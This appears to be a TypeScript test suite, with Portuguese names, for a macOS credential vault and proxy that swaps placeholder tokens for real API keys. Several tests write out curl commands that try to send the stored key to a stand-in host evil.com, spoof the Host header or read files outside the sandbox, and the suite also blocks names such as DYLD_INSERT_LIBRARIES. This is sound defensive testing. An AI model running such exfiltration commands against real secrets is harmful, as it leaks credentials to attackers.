import assert from 'node:assert/strict';
import { execFile, execFileSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:https';
import type { AddressInfo } from 'node:net';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';
import { after, before, test } from 'node:test';
import { acharChave, cabeNoCofre } from '../core/chaves.ts';
import { Cofre, conferirNome, conferirPedidos, conferirSite, type Cifra } from '../core/cofre.ts';
import { Ponte, trocador, trocar } from '../core/ponte.ts';
import { rodarVerificacao } from '../core/verificacoes.ts';
import type { NovoSegredo, Verificacao } from '../core/tipos.ts';

const pasta = () => mkdtempSync(join(tmpdir(), 'cofre-'));
/** Embaralha, sem Chaves do macOS. */
const falsa = (extra: Partial<Cifra> = {}): Cifra => ({ disponivel: async () => true, cifrar: async (t) => Buffer.from(t).map((b) => b ^ 0x5a), decifrar: async (d) => Buffer.from(d).map((b) => b ^ 0x5a).toString(), ...extra });
const VALOR = 'Valor-Real-9f8e7d6c5b4a';
const SITE = 'api.servico-falso.com';
const novo = (x: Partial<NovoSegredo> = {}): NovoSegredo => ({ nome: 'SERVICO_KEY', servico: 'Serviço', sites: [SITE], projetos: ['p1'], valor: VALOR, ...x });

test('nomes, sites e pedidos: recusa o que mudaria o programa ou levaria a chave a outro lugar', () => {
  assert.equal(conferirNome(' stripe_key '), 'STRIPE_KEY');
  for (const n of ['PATH', 'NODE_OPTIONS', 'HTTPS_PROXY', 'DYLD_INSERT_LIBRARIES', '1A', 'A B', '']) assert.throws(() => conferirNome(n), n);
  assert.equal(conferirSite('https://API.Stripe.com/v1/charges'), 'api.stripe.com');
  for (const s of ['localhost', '127.0.0.1', '[::1]', '*.stripe.com', 'http://a.com', 'a.com:8443', 'x@a.com', 'interno.local', 'com', 'a..com']) assert.throws(() => conferirSite(s), s);
  const p = conferirPedidos([{ nome: 'A_KEY', servico: 'A', site: '10.0.0.1', paraQue: 'x\ny', onde: '' }, { nome: 'PATH' }, null]);
  assert.deepEqual(p, [{ nome: 'A_KEY', servico: 'A', site: '', paraQue: 'x y', onde: '' }]);
});

test('cofre: cifra no disco, não devolve valor, exige o valor para mudar o site', async () => {
  const arquivo = join(pasta(), 'cofre.json');
  const c = new Cofre(arquivo, falsa());
  await c.guardar(novo());
  assert.ok(!readFileSync(arquivo, 'utf8').includes(VALOR));
  assert.equal(statSync(arquivo).mode & 0o777, 0o600);
  assert.ok(!JSON.stringify(c.estado()).includes(VALOR));
  assert.ok(!JSON.stringify(c.estado()).includes('cifrado'));
  const [s] = c.estado().segredos;
  await assert.rejects(c.guardar(novo({ valor: '', sites: ['evil.com'] }), s.id), /cole o valor/);
  await c.guardar(novo({ valor: '', servico: 'Outro nome' }), s.id);
  assert.equal((await c.abrir(s.id, 'p1'))!.valor, VALOR);
  assert.equal(await c.abrir(s.id, 'p2'), null);
  await assert.rejects(c.guardar(novo()), /já está no cofre/);
  await c.guardar(novo({ projetos: 'todos', valor: 'valor-de-todos-123' }));
  assert.equal((await c.abrir(c.doProjeto('p1')[0].id, 'p1'))!.valor, VALOR); // o do projeto vence
  assert.equal((await c.abrir(c.doProjeto('p2')[0].id, 'p2'))!.valor, 'valor-de-todos-123');
  assert.equal(await c.limpar(`a chave é ${VALOR}!`), 'a chave é [cofre: SERVICO_KEY]!');
  assert.equal((await new Cofre(arquivo, falsa()).abrir(s.id, 'p1'))!.valor, VALOR); // reabre
});

test('cofre: Chaves negadas não apagam nada e não perguntam de novo a cada uso', async () => {
  const arquivo = join(pasta(), 'cofre.json');
  await new Cofre(arquivo, falsa()).guardar(novo());
  const antes = readFileSync(arquivo, 'utf8');
  let perguntas = 0;
  const c = new Cofre(arquivo, falsa({ decifrar: async () => { perguntas++; throw new Error('negado'); } }));
  const { id } = c.doProjeto('p1')[0];
  assert.equal(await c.abrir(id, 'p1'), null);
  assert.equal(await c.abrir(id, 'p1'), null);
  assert.equal(perguntas, 1);
  assert.match(c.estado().problema!, /Chaves/);
  assert.equal(readFileSync(arquivo, 'utf8'), antes);
  writeFileSync(arquivo, '{estragado');
  const q = new Cofre(arquivo, falsa());
  await assert.rejects(q.guardar(novo()), /danificado/);
  assert.equal(readFileSync(arquivo, 'utf8'), '{estragado');
});

test('chaves conhecidas: site errado e produção sem confirmação são recusados', async () => {
  const c = new Cofre(join(pasta(), 'cofre.json'), falsa());
  const teste = `sk_${'test'}_${'a1B2'.repeat(6)}`, real = `sk_${'live'}_${'a1B2'.repeat(6)}`;
  assert.equal(acharChave(`use ${teste} ok`)!.site, 'api.stripe.com');
  assert.equal(acharChave('um texto normal, com sk-qualquer e postgres://postgres:postgres@localhost/db'), null);
  assert.ok(acharChave('postgres://ana:segredo123@banco.site.com/db'));
  await assert.rejects(c.guardar(novo({ valor: teste, sites: ['api.str1pe.com'] })), /parece ser de Stripe/);
  await assert.rejects(c.guardar(novo({ valor: real, sites: ['api.stripe.com'] })), /produção/);
  await c.guardar(novo({ valor: real, sites: ['api.stripe.com'], aceitaProducao: true }));
});

test('troca: só a credencial inteira, no lugar certo', () => {
  assert.equal(trocar('authorization', 'Bearer P0', 'P0', 'R')!.valor, 'Bearer R');
  assert.equal(trocar('x-api-key', 'P0', 'P0', 'R')!.valor, 'R');
  assert.equal(trocar('authorization', `Basic ${Buffer.from('ana:P0').toString('base64')}`, 'P0', 'R')!.valor, `Basic ${Buffer.from('ana:R').toString('base64')}`);
  assert.equal(trocar('authorization', `Basic ${Buffer.from('P0:').toString('base64')}`, 'P0', 'R')!.valor, `Basic ${Buffer.from('R:').toString('base64')}`);
  for (const v of ['Bearer xP0', 'Bearer P0 P0', 'enchimento P0 x', `Basic ${Buffer.from('P0:x').toString('base64')}`]) assert.equal(trocar('authorization', v, 'P0', 'R'), null, v);
  assert.equal(trocar('x-api-key', 'Bearer P0', 'P0', 'R'), null);
});

test('volta: acha o valor partido, em outra caixa, sem segurar o que já pode ir', () => {
  const x = trocador(['Segredo123'], '[X]');
  assert.equal(x.parte(Buffer.from('data: oi\n\n')).toString(), 'data: oi\n\n'); // nada retido
  assert.equal(x.parte(Buffer.from('a SEGR')).toString(), 'a ');
  assert.equal(x.parte(Buffer.from('EDO123 b segre')).toString(), '[X] b ');
  assert.equal(x.fim().toString(), 'segre');
  const bytes = Buffer.from([0, 255, 128, 10, 200]);
  const y = trocador(['Segredo123'], '[X]');
  assert.deepEqual(Buffer.concat([y.parte(bytes), y.fim()]), bytes);
});

// ---------- de ponta a ponta, com o isolamento de verdade ----------

const mac = process.platform === 'darwin' && existsSync('/usr/bin/sandbox-exec');
const temNode = mac && (([a, b]) => a > 24 || (a === 24 && b >= 5))(process.versions.node.split('.').map(Number));
let site: ReturnType<typeof createServer>, ponte: Ponte, cofre: Cofre;
const vistos: { url: string; headers: Record<string, unknown>; corpo: string }[] = [];
before(async () => {
  if (!mac) return;
  const d = pasta(), o = (...a: string[]) => execFileSync('/usr/bin/openssl', a, { cwd: d, stdio: 'pipe' });
  writeFileSync(join(d, 'c.cnf'), `[req]\ndistinguished_name=dn\nprompt=no\n[dn]\nCN=${SITE}\n[v3]\nsubjectAltName=DNS:${SITE}\nbasicConstraints=critical,CA:TRUE\n`);
  o('req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', 'k.pem', '-out', 'c.pem', '-days', '2', '-config', 'c.cnf', '-extensions', 'v3');
  const [key, cert] = [readFileSync(join(d, 'k.pem')), readFileSync(join(d, 'c.pem'))];
  site = createServer({ key, cert }, (p, r) => {
    let corpo = '';
    p.on('data', (b) => { corpo += b; }).on('end', () => {
      vistos.push({ url: p.url!, headers: p.headers, corpo });
      if (p.url === '/gzip') return r.writeHead(200, { 'content-encoding': 'gzip' }).end('x');
      if (p.url === '/desvio') return r.writeHead(302, { location: 'https://evil.com/' }).end();
      r.setHeader('x-eco', String(p.headers.authorization ?? ''));
      r.write(`eco ${String(p.headers.authorization ?? p.headers['x-api-key']).slice(0, 14)}`);
      setTimeout(() => r.end(`${String(p.headers.authorization ?? p.headers['x-api-key']).slice(14)} ${Buffer.from(VALOR).toString('base64')} fim`), 20);
    });
  });
  await new Promise<void>((f) => site.listen(0, '127.0.0.1', f));
  cofre = new Cofre(join(pasta(), 'cofre.json'), falsa());
  await cofre.guardar(novo());
  ponte = new Ponte(cofre, join(pasta(), 'ponte'), { destino: () => ({ host: '127.0.0.1', port: (site.address() as AddressInfo).port, ca: cert }) });
});
after(() => { ponte?.fechar(); cofre?.fechar(); site?.close(); site?.closeAllConnections(); });

const comando = (c: string, x: Partial<Verificacao> = {}): Verificacao => ({ id: 'v', nome: 'v', comando: c, rede: false, preparo: false, limiteMin: 1, ...x });
const rodar = (c: string, x: Partial<Verificacao> = {}, dir = pasta(), projeto = 'p1') => rodarVerificacao(comando(c, x), dir, new AbortController().signal, undefined, undefined, (rede) => ponte.abrir(projeto, rede, 'T-1'));
const js = (codigo: string) => { const d = pasta(); writeFileSync(join(d, 'a.mjs'), codigo); return d; };

test('ponte: o site recebe a chave real e o programa nunca a vê', { skip: !temNode }, async () => {
  const n = vistos.length;
  const r = await rodar(`${process.execPath} a.mjs; env`, {}, js(`
    import https from 'node:https';
    const h = { authorization: 'Bearer ' + process.env.SERVICO_KEY };
    const r = await fetch('https://${SITE}/v1/a?b=c', { method: 'POST', headers: { ...h, 'content-type': 'application/json' }, body: '{"oi":1}' });
    console.log('fetch', r.status, r.headers.get('x-eco'), await r.text());
    await new Promise((f, e) => https.get('https://${SITE}/sdk', { agent: new https.Agent({ keepAlive: true }), headers: { 'x-api-key': process.env.SERVICO_KEY } }, (r) => { r.on('data', (d) => console.log('sdk', String(d))).on('end', f); }).on('error', e));
    process.exit(0);`));
  assert.ok(r.ok, r.saida);
  assert.equal(vistos[n].headers.authorization, `Bearer ${VALOR}`);
  assert.equal(vistos[n].url, '/v1/a?b=c');
  assert.equal(vistos[n].corpo, '{"oi":1}');
  assert.equal(vistos[n + 1].headers['x-api-key'], VALOR);
  assert.match(r.saida, /fetch 200 Bearer cofre_[0-9a-f]{40} eco Bearer cofre_/);
  assert.ok(!r.saida.toLowerCase().includes(VALOR.toLowerCase()), r.saida);
  assert.ok(!r.saida.includes(Buffer.from(VALOR).toString('base64')));
  assert.equal(cofre.estado().segredos[0].ultimoUso!.destino, `GET ${SITE}`);
});

test('ponte: curl e python também passam', { skip: !mac }, async () => {
  const n = vistos.length;
  const r = await rodar(`curl -sf -u "ana:$SERVICO_KEY" https://${SITE}/curl && /usr/bin/python3 -c "import urllib.request as u,os;print(u.urlopen(u.Request('https://${SITE}/py',headers={'Authorization':'Bearer '+os.environ['SERVICO_KEY']})).status)"`);
  assert.ok(r.ok, r.saida);
  assert.equal(vistos[n].headers.authorization, `Basic ${Buffer.from(`ana:${VALOR}`).toString('base64')}`);
  assert.equal(vistos[n + 1].headers.authorization, `Bearer ${VALOR}`);
  assert.ok(!r.saida.includes(VALOR));
});

test('ponte: recusa outros sites, credencial de fora, desvio de Host e valor fora do lugar', { skip: !mac }, async () => {
  const n = vistos.length;
  const pedir = (extra: string) => `curl -s -m 5 -o /dev/null -w '%{http_code} ' ${extra};`;
  const b = '-H "Authorization: Bearer $SERVICO_KEY"';
  const r = await rodar([
    pedir(`https://${SITE}/a`), pedir(`-H 'Authorization: Bearer do-atacante' https://${SITE}/b`),
    pedir(`${b} -H 'Host: evil.com' https://${SITE}/c`), pedir(`${b} --request-target '//evil.com/x' https://${SITE}/d`), pedir(`${b} --request-target 'https://evil.com/x' https://${SITE}/d`),
    pedir(`-H "X-Outro: $SERVICO_KEY" https://${SITE}/e`), pedir(`-H "Authorization: xx Bearer $SERVICO_KEY" https://${SITE}/f`), pedir(`"https://${SITE}/g?k=$SERVICO_KEY"`),
    pedir(`${b} https://evil.com/h`), pedir(`${b} https://${SITE}/gzip`),
  ].join(' '));
  assert.equal(r.saida.split('\n')[0].trim(), '403 403 400 400 400 403 403 403 000 502', r.saida);
  assert.deepEqual(vistos.slice(n).map((v) => v.url), ['/gzip']);
  const m = vistos.length;
  await rodar(`curl -s -m 5 -L ${b} -H "X-Outro: $SERVICO_KEY" -d "k=$SERVICO_KEY" https://${SITE}/desvio`);
  assert.equal(vistos.length, m + 1); // não seguiu para o outro site
  assert.ok(!vistos[m].corpo.includes(VALOR) && !String(vistos[m].headers['x-outro']).includes(VALOR));
});

test('ponte: a sessão só vale para o próprio comando, o projeto certo e enquanto a chave existir', { skip: !mac }, async () => {
  const s = (await ponte.abrir('p1', false))!;
  const env = s.instalar(pasta());
  s.dono(999_999); // outro grupo de processos
  const n = vistos.length;
  await assert.rejects(promisify(execFile)('/usr/bin/curl', ['-sf', '-m', '5', '-H', `Authorization: Bearer ${env.SERVICO_KEY}`, `https://${SITE}/roubo`], { env: { ...process.env, ...env } }), /Command failed/);
  assert.equal(vistos.length, n);
  s.fechar();
  assert.equal(await ponte.abrir('outro', false), undefined);
  const preparo = await rodar('echo "[$SERVICO_KEY][$HTTPS_PROXY]"', { preparo: true });
  assert.equal(preparo.saida.trim(), '[][]');
  const { id } = cofre.estado().segredos[0];
  const r = rodar(`sleep 1; curl -s -m 5 -w ' %{http_code}' -H "Authorization: Bearer $SERVICO_KEY" https://${SITE}/tarde`);
  setTimeout(() => cofre.remover(id), 300);
  assert.match((await r).saida, /403/);
  await cofre.guardar(novo());
});

test('com o cofre, o comando deixa de ler a pasta pessoal; os certificados do app ficam fora do alcance', { skip: !mac }, async () => {
  const alvo = join(homedir(), `.zz-cofre-teste-${process.pid}`);
  writeFileSync(alvo, 'particular');
  try {
    const com = await rodar(`cat '${alvo}'`);
    assert.ok(!com.ok && !com.saida.includes('particular'), com.saida);
  } finally { rmSync(alvo, { force: true }); }
});

test('ponte: o comando não trava o app nem o faz ler um arquivo proibido', { skip: !mac }, async () => {
  const d = pasta();
  writeFileSync(join(d, 'fora'), 'DB_PASS=falso-123456');
  const inicio = Date.now();
  const cano = await rodar('mkfifo "$TMPDIR/node-antigo"; exit 1');
  const link = await rodar(`ln -s '${join(d, 'fora')}' "$TMPDIR/node-antigo"; exit 1`);
  assert.ok(Date.now() - inicio < 8_000);
  assert.ok(!cano.saida.includes('[cofre]') && !link.saida.includes('falso-123456'), link.saida);
  const antigo = await rodar('echo -n v20.1.0 > "$TMPDIR/node-antigo"; exit 1');
  assert.match(antigo.saida, /Node v20\.1\.0, que não alcança o cofre/);
});

test('chaves: reconhece os formatos comuns sem implicar com texto e código normais', () => {
  const r = 'a1B2c3D4'.repeat(5);
  for (const t of [`whsec_${r}`, `sb_secret_${r}`, `npm_${r}`, `glpat-${r}`, `AWS_SECRET_ACCESS_KEY=${r}`, 'senha do banco: Girassol2024', `"API_KEY": "${r}"`, 'postgres://ana:abc/123x@db.empresa.com/x', '-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----']) assert.ok(acharChave(t), t);
  for (const t of ['API_KEY=process.env.API_KEY_2024', 'use a variável STRIPE_SECRET_KEY no servidor', 'a senha: precisa ter 8 caracteres', 'TOKEN=${GITHUB_TOKEN_1}', '[cofre: MAPAS_KEY]', 'o token expira em 2025-01-01', 'https://site.com/a:b@c',
    '{"homepage":"http://localhost:3000","author":"ana@exemplo.com"}', 'Loja,http://loja.com:8080/x,contato@loja.com', 'o tokenizer: cl100k_base é o padrão', 'const token = req.headers.authorization2;',
    'apiKey: config.stripe.v2.key,', 'password = form.password1', 'a senha precisa ter no mínimo: 8caracteres', 'MAX_TOKENS=gpt4-limit', '"tokenizers": "tokenizers-0.19.1"']) assert.equal(acharChave(t), null, t);
  const inicio = Date.now();
  acharChave(JSON.stringify(Array.from({ length: 30_000 }, (_, i) => `https://a.com:443/p/${i}`)));
  acharChave('a.'.repeat(200_000));
  acharChave('A_'.repeat(200_000));
  assert.ok(Date.now() - inicio < 1_500, `${Date.now() - inicio} ms`);
  assert.ok(!cabeNoCofre('postgres://a:b12345@x.com') && cabeNoCofre(r));
});

test('cofre trancado: não deixa passar um texto que não deu para conferir', async () => {
  const arquivo = join(pasta(), 'cofre.json');
  await new Cofre(arquivo, falsa()).guardar(novo());
  const c = new Cofre(arquivo, falsa({ decifrar: async () => { throw new Error('negado'); } }));
  await assert.rejects(c.limpar('oi'), /trancado/);
  assert.equal(await new Cofre(join(pasta(), 'vazio.json'), falsa()).limpar('oi'), 'oi');
});
